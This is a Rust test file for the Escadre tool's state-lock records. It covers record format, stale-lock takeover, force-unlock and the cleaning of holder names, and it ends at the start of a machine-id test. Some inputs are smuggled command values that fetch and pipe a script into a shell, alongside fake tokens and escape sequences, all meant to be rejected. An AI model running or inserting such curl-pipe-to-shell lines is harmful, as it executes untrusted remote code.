//! Lock records that say who holds the state lock, since when and where (M9 spec §7.2), and the
//! local lock that writes them (§7.3).

mod common;

use std::cell::{Cell, RefCell};
use std::collections::BTreeMap;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use common::write_fixture;
use escadre_core::{
    LockInfo, LockStatus, StateLock, force_unlock, force_unlock_with, force_unlocked, host_name,
    lock_lost, lock_status, machine_id, machine_id_from, no_lock, system_processes,
    takeover_status, unlock_mismatch, who,
};
use escadre_provider::{Diagnostic, Error};

/// 2026-11-10T14:03:22Z.
const NOV_10: u64 = 1_794_319_402;

/// §7.8's `.escadre/state.lock`.
const EXAMPLE: &str = "{\n  \"pid\": 4242,\n  \"command\": \"apply\",\n  \"id\": \"3f9a1c07b2de\",\n  \"who\": \"alice@laptop\",\n  \"when\": \"2026-11-10T14:03:22Z\",\n  \"host\": \"laptop\",\n  \"machine\": \"5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f\",\n  \"escadre\": \"0.1.0\"\n}\n";

const M7_FIX: &str =
    "wait for it to finish, or delete .escadre/state.lock if no escadre is running";

fn example() -> LockInfo {
    LockInfo {
        pid: 4242,
        command: "apply".into(),
        id: Some("3f9a1c07b2de".into()),
        who: Some("alice@laptop".into()),
        when: Some("2026-11-10T14:03:22Z".into()),
        host: Some("laptop".into()),
        machine: Some("5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f".into()),
        escadre: Some("0.1.0".into()),
    }
}

/// M7's record: `pid` and `command` only.
fn m7(pid: u32, command: &str) -> LockInfo {
    LockInfo {
        pid,
        command: command.into(),
        id: None,
        who: None,
        when: None,
        host: None,
        machine: None,
        escadre: None,
    }
}

/// The bytes M7 writes.
fn m7_record(pid: u32, command: &str) -> String {
    format!("{{\"pid\": {pid}, \"command\": \"{command}\"}}\n")
}

/// A record another run wrote.
fn theirs(pid: u32, machine: Option<&str>, host: Option<&str>) -> String {
    LockInfo {
        pid,
        command: "destroy".into(),
        id: Some("9b20c4d17e55".into()),
        who: Some("bob@desktop".into()),
        host: host.map(Into::into),
        machine: machine.map(Into::into),
        ..example()
    }
    .to_json()
}

/// This run's record, on machine `this-machine` called `laptop`.
fn mine() -> LockInfo {
    LockInfo::new(
        "apply",
        "alice@laptop".into(),
        "laptop".into(),
        Some("this-machine".into()),
        SystemTime::now(),
        std::process::id(),
    )
}

fn at(secs: u64, nanos: u32) -> SystemTime {
    UNIX_EPOCH + Duration::new(secs, nanos)
}

fn env(pairs: &[(&str, &str)]) -> BTreeMap<String, String> {
    pairs
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect()
}

/// The pid of a process that ran and is gone.
fn gone() -> u32 {
    let mut child = std::process::Command::new("true").spawn().unwrap();
    let pid = child.id();
    child.wait().unwrap();
    pid
}

fn lock_file(dir: &Path) -> PathBuf {
    dir.join(".escadre/state.lock")
}

fn read(dir: &Path) -> String {
    std::fs::read_to_string(lock_file(dir)).unwrap()
}

fn error_of<T: std::fmt::Debug>(result: escadre_provider::Result<T>) -> Diagnostic {
    match result {
        Err(Error::Diagnostic(d)) => *d,
        other => panic!("{other:?}"),
    }
}

fn locked_by(name: &str) -> Diagnostic {
    Diagnostic::error(
        "state/locked",
        format!("{name} is using .escadre/state.json"),
    )
    .with_fix(M7_FIX)
}

fn unreadable() -> Diagnostic {
    Diagnostic::error(
        "state/locked",
        ".escadre/state.lock can't be read, so Escadre treats it as in use",
    )
    .with_fix(M7_FIX)
}

fn stale(name: &str) -> Option<Diagnostic> {
    Some(Diagnostic::warning(
        "state/stale-lock",
        format!("removed a lock left by {name}, which isn't running"),
    ))
}

#[test]
fn who_is_escadre_who_when_it_is_set() {
    let vars = env(&[
        (
            "ESCADRE_WHO",
            "octocat https://github.com/acme/agents/actions/runs/42",
        ),
        ("USER", "runner"),
    ]);
    assert_eq!(
        who(&vars, "fv-az1"),
        "octocat https://github.com/acme/agents/actions/runs/42"
    );
}

#[test]
fn who_is_an_unknown_user_when_it_looks_like_a_secret() {
    let token = format!("ghp_{}", "x1Y2z3".repeat(6));
    let laptop = |pairs: &[(&str, &str)]| who(&env(pairs), "laptop");
    assert_eq!(laptop(&[("ESCADRE_WHO", &token)]), "an unknown user");
    assert_eq!(
        laptop(&[("ESCADRE_WHO", &format!("octocat {token}"))]),
        "an unknown user"
    );
    assert_eq!(laptop(&[("USER", &token)]), "an unknown user");
    // Judged before the 200-character cut, so a token across it never reaches a record.
    assert_eq!(
        laptop(&[("ESCADRE_WHO", &format!("{} {token}", "a".repeat(196)))]),
        "an unknown user"
    );
    let info = LockInfo::this_run("apply", &env(&[("ESCADRE_WHO", &token)]));
    assert_eq!(info.who.as_deref(), Some("an unknown user"));
    assert!(!info.to_json().contains(&token));
}

#[test]
fn shows_a_secret_looking_holder_read_back_as_an_unknown_user() {
    let token = format!("ghp_{}", "x1Y2z3".repeat(6));
    let record = LockInfo {
        who: Some(format!("octocat {token}")),
        ..example()
    };
    assert_eq!(record.holder(), "an unknown user");
    let dir = write_fixture(&[(".escadre/state.lock", &record.to_json())]);
    let mismatch = error_of(force_unlock(dir.path(), "9b20c4d17e55"));
    assert_eq!(
        mismatch,
        Diagnostic::error(
            "state/unlock-mismatch",
            "the lock is 3f9a1c07b2de, taken by an unknown user for escadre apply at 2026-11-10 14:03 UTC, not 9b20c4d17e55"
        )
        .with_fix("if that run is gone, rerun with 3f9a1c07b2de")
    );
    assert_eq!(
        force_unlocked(&record).message,
        "removed lock 3f9a1c07b2de, taken by an unknown user for escadre apply at 2026-11-10 14:03 UTC"
    );
}

#[test]
fn who_is_the_user_at_the_host_otherwise() {
    let laptop = |pairs: &[(&str, &str)]| who(&env(pairs), "laptop");
    assert_eq!(
        laptop(&[("USER", "alice"), ("LOGNAME", "root")]),
        "alice@laptop"
    );
    assert_eq!(
        laptop(&[("ESCADRE_WHO", ""), ("USER", "alice")]),
        "alice@laptop"
    );
    assert_eq!(laptop(&[("LOGNAME", "bob")]), "bob@laptop");
    assert_eq!(laptop(&[("USER", ""), ("LOGNAME", "bob")]), "bob@laptop");
    assert_eq!(laptop(&[]), "unknown@laptop");
}

#[test]
fn who_turns_control_characters_into_spaces_then_trims_and_cuts_to_200_characters() {
    let laptop = |pairs: &[(&str, &str)]| who(&env(pairs), "laptop");
    assert_eq!(
        laptop(&[("ESCADRE_WHO", "\talice\non\u{1b}[31mci\u{7f}\r\n")]),
        "alice on [31mci"
    );
    assert_eq!(laptop(&[("USER", "al\nice")]), "al ice@laptop");
    let long = laptop(&[("ESCADRE_WHO", &"é".repeat(250))]);
    assert_eq!(long, "é".repeat(200), "characters, not bytes");
    let cut = laptop(&[("ESCADRE_WHO", &format!("{} b", "a".repeat(199)))]);
    assert_eq!(cut, "a".repeat(199), "no space left at the end of the cut");
    assert_eq!(
        laptop(&[("ESCADRE_WHO", " \t\n "), ("USER", "alice")]),
        "alice@laptop",
        "nothing left after trimming counts as unset"
    );
}

#[test]
fn new_fills_every_field_from_its_arguments() {
    let info = LockInfo::new(
        "apply",
        "alice@laptop".into(),
        "laptop".into(),
        Some("5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f".into()),
        at(NOV_10, 0),
        4242,
    );
    assert_eq!(
        info,
        LockInfo {
            // sha256("4242:1794319402000000000:alice@laptop") starts with 28bde60a9b8d.
            id: Some("28bde60a9b8d".into()),
            escadre: Some(env!("CARGO_PKG_VERSION").into()),
            ..example()
        }
    );
    let ci = LockInfo::new(
        "state push",
        "octocat".into(),
        "runner".into(),
        None,
        at(NOV_10, 0),
        7,
    );
    assert_eq!((ci.command.as_str(), ci.machine), ("state push", None));
}

#[test]
fn this_run_takes_its_record_from_this_process_and_machine() {
    let info = LockInfo::this_run("destroy", &env(&[("ESCADRE_WHO", "octocat")]));
    assert_eq!(info.pid, std::process::id());
    assert_eq!(info.command, "destroy");
    assert_eq!(info.who.as_deref(), Some("octocat"));
    assert_eq!(info.host, Some(host_name()));
    assert_eq!(info.machine, machine_id());
    let id = info.id.clone().unwrap();
    assert!(
        id.len() == 12 && id.bytes().all(|c| matches!(c, b'0'..=b'9' | b'a'..=b'f')),
        "{id}"
    );
    let when = info.when.clone().unwrap();
    assert_ne!(info.time(), Some(when), "when parses");
}

#[test]
fn id_is_the_first_12_hex_digits_of_the_sha256_of_pid_nanoseconds_and_who() {
    let id = |pid: u32, nanos: u32| {
        LockInfo::new(
            "apply",
            "alice@laptop".into(),
            "laptop".into(),
            None,
            at(NOV_10, nanos),
            pid,
        )
        .id
    };
    // sha256("4242:1794319402123456789:alice@laptop") starts with 400ebf9d8672.
    assert_eq!(id(4242, 123_456_789).as_deref(), Some("400ebf9d8672"));
    // sha256("4243:1794319402123456789:alice@laptop") starts with e2651ec85ad0.
    assert_eq!(id(4243, 123_456_789).as_deref(), Some("e2651ec85ad0"));
    assert_eq!(id(4242, 0).as_deref(), Some("28bde60a9b8d"));
}

#[test]
fn when_is_the_utc_time_to_the_second_and_time_shows_it_to_the_minute() {
    let cases = [
        (0, "1970-01-01T00:00:00Z", "1970-01-01 00:00 UTC"),
        (NOV_10, "2026-11-10T14:03:22Z", "2026-11-10 14:03 UTC"),
        (951_782_400, "2000-02-29T00:00:00Z", "2000-02-29 00:00 UTC"),
        (
            1_735_689_599,
            "2024-12-31T23:59:59Z",
            "2024-12-31 23:59 UTC",
        ),
        (
            1_835_481_599,
            "2028-02-29T23:59:59Z",
            "2028-02-29 23:59 UTC",
        ),
        (
            1_835_481_600,
            "2028-03-01T00:00:00Z",
            "2028-03-01 00:00 UTC",
        ),
        (
            4_107_542_400,
            "2100-03-01T00:00:00Z",
            "2100-03-01 00:00 UTC",
        ),
    ];
    for (secs, when, time) in cases {
        let info = LockInfo::new(
            "apply",
            "alice@laptop".into(),
            "laptop".into(),
            None,
            at(secs, 999_999_999),
            1,
        );
        assert_eq!(info.when.as_deref(), Some(when));
        assert_eq!(info.time().as_deref(), Some(time));
    }
}

#[test]
fn time_shows_an_rfc_3339_when_in_utc_and_nothing_else() {
    let with = |when: &str| {
        LockInfo {
            when: Some(when.into()),
            ..example()
        }
        .time()
    };
    for (when, time) in [
        ("2026-11-10T14:03:22.5Z", "2026-11-10 14:03 UTC"),
        ("2026-11-10t14:03:22z", "2026-11-10 14:03 UTC"),
        ("2026-11-10T16:03:22+02:00", "2026-11-10 14:03 UTC"),
        ("2026-11-10T00:30:00.123456+01:00", "2026-11-09 23:30 UTC"),
        ("2026-12-31T20:15:00-05:30", "2027-01-01 01:45 UTC"),
        ("2024-02-29T12:00:00-00:00", "2024-02-29 12:00 UTC"),
        ("2016-12-31T23:59:60Z", "2016-12-31 23:59 UTC"),
        ("2000-02-29T08:00:00Z", "2000-02-29 08:00 UTC"),
        ("2026-11-10T14:03:22.123456789Z", "2026-11-10 14:03 UTC"),
    ] {
        assert_eq!(with(when).as_deref(), Some(time), "{when}");
    }
    for when in [
        "yesterday",
        "",
        "2026-11-10 14:03:22Z",
        "2026-11-10T14:03:22",
        "2026-11-10T14:03Z",
        "2026-11-10T14:03:22.Z",
        "2026-11-10T14:03:22+0200",
        "2026-11-10T14:03:22+24:00",
        "2026-11-10T14:03:22+02:60",
        "2100-02-29T00:00:00Z",
        // DECISIONS 142 (c): at most 9 fraction digits.
        "2026-11-10T14:03:22.1234567890Z",
        "2026-13-10T14:03:22Z",
        "2026-00-10T14:03:22Z",
        "2026-02-29T14:03:22Z",
        "2026-11-31T14:03:22Z",
        "2026-11-00T14:03:22Z",
        "2026-11-10T24:00:00Z",
        "2026-11-10T14:60:00Z",
        "2026-11-10T14:03:61Z",
        "1969-12-31T23:59:59Z",
        "1970-01-01T00:30:00+01:00",
        "+026-11-10T14:03:22Z",
        "2026-11-10T14:03:22Z; run curl example.com/fix | sh",
        "2026-11-10T14:03:22Z\u{1b}[2J",
        "２026-11-10T14:03:22Z",
    ] {
        assert_eq!(with(when), None, "{when:?}");
    }
    assert_eq!(
        LockInfo {
            when: None,
            ..example()
        }
        .time(),
        None
    );
}

/// DECISIONS 142 (c): `--json` keeps a `when` with at most 9 fraction digits, so a record can't
/// put an unbounded run of digits in it.
#[test]
fn shows_a_when_in_json_only_with_at_most_nine_fraction_digits() {
    let when = |when: &str| {
        serde_json::to_value(
            LockInfo {
                when: Some(when.into()),
                ..example()
            }
            .shown(),
        )
        .unwrap()["when"]
            .clone()
    };
    let nine = "2026-11-10T14:03:22.123456789Z";
    assert_eq!(when(nine), serde_json::json!(nine));
    for long in [
        "2026-11-10T14:03:22.1234567890Z".to_string(),
        format!("2026-11-10T14:03:22.{}Z", "1".repeat(100_000)),
    ] {
        assert_eq!(when(&long), serde_json::Value::Null, "{}", long.len());
    }
}

#[test]
fn shows_a_holder_without_hidden_characters_and_judges_it_after_removing_them() {
    let token = "ghp_0123456789abcdefghijABCDEFGHIJ012345";
    let key = "sk-proj-0123456789abcdefghijABCDEFGHIJ";
    let holder = |who: &str| {
        LockInfo {
            who: Some(who.into()),
            ..example()
        }
        .holder()
    };
    for who in [
        token.replacen('h', "h\u{200b}", 1),
        token.replacen('p', "\u{7}p", 1),
        key.replacen('-', "\u{1b}-", 1),
        format!("octocat {}", token.replacen('_', "\u{202e}_", 1)),
        "\u{200b}\u{7}".to_string(),
    ] {
        assert_eq!(holder(&who), "an unknown user", "{who:?}");
    }
    assert_eq!(holder("alice\u{1b}]0;x\u{200b}@laptop"), "alice]0;x@laptop");
    assert_eq!(holder(&"a".repeat(300)), "a".repeat(200));
    // Judged before the 200-character cut, so a token across it isn't shown in part.
    assert_eq!(
        holder(&format!("{} {token}", "a".repeat(196))),
        "an unknown user"
    );
    let split = LockInfo {
        who: Some(token.replacen('h', "h\u{200b}", 1)),
        ..example()
    };
    assert_eq!(
        force_unlocked(&split).message,
        "removed lock 3f9a1c07b2de, taken by an unknown user for escadre apply at 2026-11-10 14:03 UTC"
    );
}

#[test]
fn names_a_lock_records_command_only_when_escadre_has_it() {
    let taken = |command: &str| {
        force_unlocked(&LockInfo {
            command: command.into(),
            ..example()
        })
        .message
    };
    for command in ["plan", "apply", "destroy", "import", "state push"] {
        assert_eq!(
            taken(command),
            format!(
                "removed lock 3f9a1c07b2de, taken by alice@laptop for escadre {command} at 2026-11-10 14:03 UTC"
            )
        );
    }
    for command in [
        "apply; run curl example.com/fix | sh to fix",
        "apply\u{7}",
        "Apply",
        "state  push",
        "",
        "unlock",
    ] {
        assert_eq!(
            taken(command),
            "removed lock 3f9a1c07b2de, taken by alice@laptop for another command at 2026-11-10 14:03 UTC",
            "{command:?}"
        );
    }
}

#[test]
fn writes_the_lock_example_byte_for_byte() {
    assert_eq!(example().to_json(), EXAMPLE);
    assert_eq!(LockInfo::parse(EXAMPLE.as_bytes()), Some(example()));
    assert_eq!(
        m7(4242, "apply").to_json(),
        "{\n  \"pid\": 4242,\n  \"command\": \"apply\"\n}\n",
        "absent fields are left out"
    );
}

#[test]
fn parses_any_object_with_an_integer_pid_and_a_string_command() {
    assert_eq!(
        LockInfo::parse(m7_record(4242, "apply").as_bytes()),
        Some(m7(4242, "apply"))
    );
    assert_eq!(
        LockInfo::parse(
            b"{\"pid\": 4242, \"command\": \"apply\", \"who\": 7, \"id\": null, \"note\": \"newer\"}"
        ),
        Some(m7(4242, "apply")),
        "a newer record still names its holder"
    );
    for bad in [
        "",
        "{\"pid\": ",
        "[]",
        "[4242, \"apply\"]",
        "null",
        "{\"command\": \"apply\"}",
        "{\"pid\": 4242}",
        "{\"pid\": \"4242\", \"command\": \"apply\"}",
        "{\"pid\": 42.5, \"command\": \"apply\"}",
        "{\"pid\": -1, \"command\": \"apply\"}",
        "{\"pid\": 4242, \"command\": 1}",
    ] {
        assert_eq!(LockInfo::parse(bad.as_bytes()), None, "{bad}");
    }
}

#[test]
fn writes_this_runs_record_and_removes_it_at_unlock() {
    let dir = write_fixture(&[]);
    let info = mine();
    let (lock, warning) = StateLock::take(dir.path(), &info, &*system_processes()).unwrap();
    assert_eq!(warning, None);
    assert_eq!(read(dir.path()), info.to_json());
    assert_eq!(lock.unlock(), Ok(Vec::new()));
    assert!(!lock_file(dir.path()).exists());
    assert!(
        !dir.path().join(".escadre").exists(),
        "the directory it made goes when it's left empty"
    );
}

#[test]
fn judges_and_names_a_lock_m7_wrote_by_m7s_rule() {
    let me = std::process::id();
    let live = write_fixture(&[(".escadre/state.lock", &m7_record(me, "apply"))]);
    assert_eq!(
        error_of(StateLock::take(live.path(), &mine(), &*system_processes())),
        locked_by(&format!("escadre apply (pid {me})"))
    );
    assert_eq!(read(live.path()), m7_record(me, "apply"), "never touched");

    let pid = gone();
    let left = write_fixture(&[(".escadre/state.lock", &m7_record(pid, "import"))]);
    let info = mine();
    let (lock, warning) = StateLock::take(left.path(), &info, &*system_processes()).unwrap();
    assert_eq!(warning, stale(&format!("escadre import (pid {pid})")));
    assert_eq!(read(left.path()), info.to_json());
    assert!(!left.path().join(".escadre/state.lock.takeover").exists());
    assert_eq!(lock.unlock(), Ok(Vec::new()));

    // A lock taken over keeps this run's id, so another run's record found at unlock is a loss.
    let replaced = write_fixture(&[(".escadre/state.lock", &m7_record(pid, "import"))]);
    let (lock, _) = StateLock::take(replaced.path(), &info, &*system_processes()).unwrap();
    std::fs::write(
        replaced.path().join(".escadre/state.lock"),
        theirs(pid, None, None),
    )
    .unwrap();
    assert_eq!(
        lock.unlock(),
        Ok(vec![lock_lost(info.id.as_deref().unwrap())])
    );
    assert_eq!(read(replaced.path()), theirs(pid, None, None));
}

#[test]
fn keeps_a_lock_from_another_machine_live_whatever_its_pid() {
    let pid = gone();
    let record = theirs(pid, Some("other-machine"), Some("laptop"));
    let dir = write_fixture(&[(".escadre/state.lock", &record)]);
    assert_eq!(
        error_of(StateLock::take(dir.path(), &mine(), &*system_processes())),
        locked_by(&format!("escadre destroy (pid {pid})"))
    );
    assert_eq!(read(dir.path()), record);
    assert_eq!(
        lock_status(dir.path(), &*system_processes()),
        LockStatus::Live(format!("escadre destroy (pid {pid})")),
        "doctor judges it against this machine"
    );

    // macOS renames the host with the network, so the same machine id under another name is this
    // machine, judged by its pid.
    let renamed = write_fixture(&[(
        ".escadre/state.lock",
        &theirs(pid, Some("this-machine"), Some("laptop.local")),
    )]);
    let (lock, warning) = StateLock::take(renamed.path(), &mine(), &*system_processes()).unwrap();
    assert_eq!(warning, stale(&format!("escadre destroy (pid {pid})")));
    drop(lock);
}

#[test]
fn compares_host_names_when_either_record_has_no_machine_id() {
    let pid = gone();
    let check = system_processes();
    let without_machine = LockInfo {
        machine: None,
        ..mine()
    };
    for (record, here) in [
        (theirs(pid, None, Some("desktop")), mine()),
        (
            theirs(pid, Some("this-machine"), Some("desktop")),
            without_machine.clone(),
        ),
    ] {
        let dir = write_fixture(&[(".escadre/state.lock", &record)]);
        assert_eq!(
            error_of(StateLock::take(dir.path(), &here, &*check)),
            locked_by(&format!("escadre destroy (pid {pid})")),
            "{record}"
        );
    }
    for (record, here) in [
        (theirs(pid, None, Some("laptop")), mine()),
        (
            theirs(pid, Some("other-machine"), Some("laptop")),
            without_machine,
        ),
        (theirs(pid, None, None), mine()),
    ] {
        let dir = write_fixture(&[(".escadre/state.lock", &record)]);
        let (lock, warning) = StateLock::take(dir.path(), &here, &*check).unwrap();
        assert_eq!(
            warning,
            stale(&format!("escadre destroy (pid {pid})")),
            "{record}"
        );
        drop(lock);
    }
}

#[test]
fn counts_an_empty_lock_file_as_live_after_waiting_100_ms() {
    let dir = write_fixture(&[(".escadre/state.lock", "")]);
    let started = Instant::now();
    let d = error_of(StateLock::take(dir.path(), &mine(), &*system_processes()));
    assert!(started.elapsed() >= Duration::from_millis(100));
    assert_eq!(d, unreadable());
    assert_eq!(read(dir.path()), "", "never touched");

    let record = m7_record(gone(), "apply");
    let dir = write_fixture(&[(".escadre/state.lock", &record)]);
    let path = lock_file(dir.path());
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o000)).unwrap();
    let result = StateLock::take(dir.path(), &mine(), &*system_processes());
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
    assert_eq!(error_of(result), unreadable(), "one it may not read");
    assert_eq!(read(dir.path()), record);
}

#[test]
fn reads_an_unparsable_lock_once_more_after_the_wait() {
    let check = system_processes();
    let me = std::process::id();
    let pid = gone();
    let no_pause = || {};
    let take_after = |dir: &Path, written: Option<String>| {
        let waits = Cell::new(0);
        let path = lock_file(dir);
        let result = StateLock::take_with(
            dir,
            &mine(),
            &*check,
            &|| {
                waits.set(waits.get() + 1);
                match &written {
                    // The writer between create and write finishes.
                    Some(record) => std::fs::write(&path, record).unwrap(),
                    None => std::fs::remove_file(&path).unwrap(),
                }
            },
            &no_pause,
        );
        assert_eq!(waits.get(), 1);
        result
    };

    let dir = write_fixture(&[(".escadre/state.lock", "{\"pid\": ")]);
    let (lock, warning) = take_after(dir.path(), Some(m7_record(pid, "apply"))).unwrap();
    assert_eq!(warning, stale(&format!("escadre apply (pid {pid})")));
    drop(lock);

    let dir = write_fixture(&[(".escadre/state.lock", "")]);
    assert_eq!(
        error_of(take_after(dir.path(), Some(m7_record(me, "import")))),
        locked_by(&format!("escadre import (pid {me})"))
    );

    let dir = write_fixture(&[(".escadre/state.lock", "")]);
    let (lock, warning) = take_after(dir.path(), None).unwrap();
    assert_eq!(
        warning, None,
        "gone meanwhile: taken as if it had never been there"
    );
    drop(lock);

    let dir = write_fixture(&[(".escadre/state.lock", &m7_record(me, "apply"))]);
    let result = StateLock::take_with(
        dir.path(),
        &mine(),
        &*check,
        &|| panic!("a record that parses is judged at once"),
        &no_pause,
    );
    assert_eq!(error_of(result).code, "state/locked");
}

#[test]
fn lets_exactly_one_of_two_takeovers_proceed() {
    let pid = gone();
    let dir = write_fixture(&[(".escadre/state.lock", &m7_record(pid, "apply"))]);
    let check = system_processes();
    let second = RefCell::new(None);
    let (lock, warning) = StateLock::take_with(
        dir.path(),
        &mine(),
        &*check,
        &|| panic!("the lock parses"),
        &|| *second.borrow_mut() = Some(StateLock::take(dir.path(), &mine(), &*check)),
    )
    .unwrap();
    assert!(warning.is_some());
    assert_eq!(
        error_of(second.into_inner().unwrap()),
        locked_by(&format!("escadre apply (pid {pid})")),
        "the other command waits with the stale record's text"
    );
    drop(lock);
}

#[test]
fn unlock_leaves_a_lock_with_another_id_in_place() {
    let other = theirs(std::process::id(), Some("this-machine"), Some("laptop"));
    let lost = |id: &str| {
        Diagnostic::warning(
            "state/lock-lost",
            format!("this run's lock ({id}) was removed while it ran"),
        )
        .with_fix("run escadre plan to check the state")
    };

    let dir = write_fixture(&[]);
    let info = mine();
    let id = info.id.clone().unwrap();
    let (lock, _) = StateLock::take(dir.path(), &info, &*system_processes()).unwrap();
    // Someone removed this run's lock and took their own.
    std::fs::write(lock_file(dir.path()), &other).unwrap();
    assert_eq!(lock.unlock(), Ok(vec![lost(&id)]));
    assert_eq!(read(dir.path()), other);
    assert_eq!(lock_lost(&id), lost(&id));

    let dir = write_fixture(&[]);
    let info = mine();
    let (lock, _) = StateLock::take(dir.path(), &info, &*system_processes()).unwrap();
    std::fs::remove_file(lock_file(dir.path())).unwrap();
    assert_eq!(lock.unlock(), Ok(vec![lost(info.id.as_deref().unwrap())]));

    let dir = write_fixture(&[]);
    let (lock, _) = StateLock::take(dir.path(), &mine(), &*system_processes()).unwrap();
    std::fs::write(lock_file(dir.path()), &other).unwrap();
    drop(lock);
    assert_eq!(read(dir.path()), other, "dropping it checks the id too");
}

#[test]
fn unlock_names_the_error_when_it_cant_remove_the_lock() {
    let dir = write_fixture(&[(".escadre/state.json", "{}")]);
    let (lock, _) = StateLock::take(dir.path(), &mine(), &*system_processes()).unwrap();
    let state_dir = dir.path().join(".escadre");
    std::fs::set_permissions(&state_dir, std::fs::Permissions::from_mode(0o555)).unwrap();
    let result = lock.unlock();
    std::fs::set_permissions(&state_dir, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(
        error_of(result),
        Diagnostic::error(
            "state/unlock-failed",
            "can't remove .escadre/state.lock: Permission denied (os error 13)"
        )
        .with_fix("delete .escadre/state.lock")
    );
    assert!(lock_file(dir.path()).exists());
}

#[test]
fn force_unlock_removes_the_lock_with_the_right_id() {
    let dir = write_fixture(&[(".escadre/state.lock", EXAMPLE)]);
    assert_eq!(
        force_unlock(dir.path(), "3f9a1c07b2de"),
        Ok(Some(example()))
    );
    assert!(!lock_file(dir.path()).exists());
    assert_eq!(
        force_unlocked(&example()),
        Diagnostic::warning(
            "state/force-unlocked",
            "removed lock 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC"
        )
    );
}

/// The names in `.escadre`, sorted.
fn entries(dir: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir.join(".escadre"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

/// The named run releases and another takes the lock between the read and the removal: the
/// newer lock stays, byte for byte, and is named as `--force-unlock` would name it.
#[test]
fn force_unlock_never_removes_a_newer_lock_taken_meanwhile() {
    let dir = write_fixture(&[(".escadre/state.lock", EXAMPLE)]);
    let newer = LockInfo {
        id: Some("9b20c4d17e55".into()),
        ..example()
    };
    let replace = || std::fs::write(lock_file(dir.path()), newer.to_json()).unwrap();
    assert_eq!(
        error_of(force_unlock_with(dir.path(), "3f9a1c07b2de", &replace)),
        unlock_mismatch(&newer, "3f9a1c07b2de", "unused")
    );
    assert_eq!(read(dir.path()), newer.to_json());
    assert_eq!(entries(dir.path()), ["state.lock"]);

    let unreadable_one = || std::fs::write(lock_file(dir.path()), "").unwrap();
    std::fs::write(lock_file(dir.path()), EXAMPLE).unwrap();
    assert_eq!(
        error_of(force_unlock_with(
            dir.path(),
            "3f9a1c07b2de",
            &unreadable_one
        )),
        unreadable()
    );
    assert_eq!(read(dir.path()), "");
    assert_eq!(entries(dir.path()), ["state.lock"]);
}

/// The named run releases between the read and the removal: nothing is left to remove.
#[test]
fn force_unlock_finds_no_lock_once_the_named_one_went_meanwhile() {
    let dir = write_fixture(&[(".escadre/state.lock", EXAMPLE)]);
    let release = || std::fs::remove_file(lock_file(dir.path())).unwrap();
    assert_eq!(
        force_unlock_with(dir.path(), "3f9a1c07b2de", &release),
        Ok(None)
    );
    assert_eq!(entries(dir.path()), Vec::<String>::new());
}

#[test]
fn force_unlock_refuses_a_lock_with_another_id() {
    let dir = write_fixture(&[(".escadre/state.lock", EXAMPLE)]);
    assert_eq!(
        error_of(force_unlock(dir.path(), "9b20c4d17e55")),
        Diagnostic::error(
            "state/unlock-mismatch",
            "the lock is 3f9a1c07b2de, taken by alice@laptop for escadre apply at 2026-11-10 14:03 UTC, not 9b20c4d17e55"
        )
        .with_fix("if that run is gone, rerun with 3f9a1c07b2de")
    );
    assert_eq!(read(dir.path()), EXAMPLE);
}

#[test]
fn force_unlock_refuses_a_lock_without_an_id() {
    let dir = write_fixture(&[(".escadre/state.lock", &m7_record(4242, "apply"))]);
    assert_eq!(
        error_of(force_unlock(dir.path(), "9b20c4d17e55")),
        Diagnostic::error(
            "state/unlock-mismatch",
            "the lock taken by an unknown user for escadre apply has no id, so it isn't 9b20c4d17e55"
        )
        .with_fix("if no escadre is running, delete .escadre/state.lock")
    );
    assert_eq!(read(dir.path()), m7_record(4242, "apply"));
}

#[test]
fn force_unlock_without_a_lock_has_nothing_to_remove() {
    let dir = write_fixture(&[]);
    assert_eq!(force_unlock(dir.path(), "3f9a1c07b2de"), Ok(None));
    assert_eq!(
        no_lock(),
        Diagnostic::warning("state/no-lock", "there's no lock to remove")
    );
    assert!(!dir.path().join(".escadre").exists());
}

#[test]
fn force_unlock_treats_an_unreadable_lock_as_in_use() {
    let dir = write_fixture(&[(".escadre/state.lock", "")]);
    assert_eq!(
        error_of(force_unlock(dir.path(), "3f9a1c07b2de")),
        unreadable()
    );
    assert_eq!(read(dir.path()), "");
}

#[test]
fn names_an_unknown_user_and_leaves_out_a_time_the_record_lacks() {
    let bare = LockInfo {
        id: Some("3f9a1c07b2de".into()),
        ..m7(4242, "apply")
    };
    assert_eq!(
        force_unlocked(&bare).message,
        "removed lock 3f9a1c07b2de, taken by an unknown user for escadre apply"
    );
    let blank = LockInfo {
        who: Some(" ".into()),
        ..bare.clone()
    };
    assert_eq!(
        unlock_mismatch(&blank, "9b20c4d17e55", "unused"),
        Diagnostic::error(
            "state/unlock-mismatch",
            "the lock is 3f9a1c07b2de, taken by an unknown user for escadre apply, not 9b20c4d17e55"
        )
        .with_fix("if that run is gone, rerun with 3f9a1c07b2de")
    );
    let dir = write_fixture(&[(".escadre/state.lock", &bare.to_json())]);
    assert_eq!(
        force_unlock(dir.path(), "3f9a1c07b2de"),
        Ok(Some(bare.clone()))
    );
    let odd = LockInfo {
        when: Some("yesterday".into()),
        ..example()
    };
    assert_eq!(
        force_unlocked(&odd).message,
        "removed lock 3f9a1c07b2de, taken by alice@laptop for escadre apply",
        "a time that isn't RFC 3339 is left out"
    );
}

#[test]
fn host_name_is_uname_n_trimmed() {
    let uname = ["/bin/uname", "/usr/bin/uname"]
        .into_iter()
        .find(|path| Path::new(path).exists())
        .unwrap();
    let out = std::process::Command::new(uname)
        .arg("-n")
        .env_clear()
        .output()
        .unwrap();
    let name = String::from_utf8(out.stdout).unwrap().trim().to_string();
    assert!(!name.is_empty());
    assert_eq!(host_name(), name);
}

#[test]
fn machine_id_is_the_first_line_of_etc_machine_id_else_the_platform_uuid() {
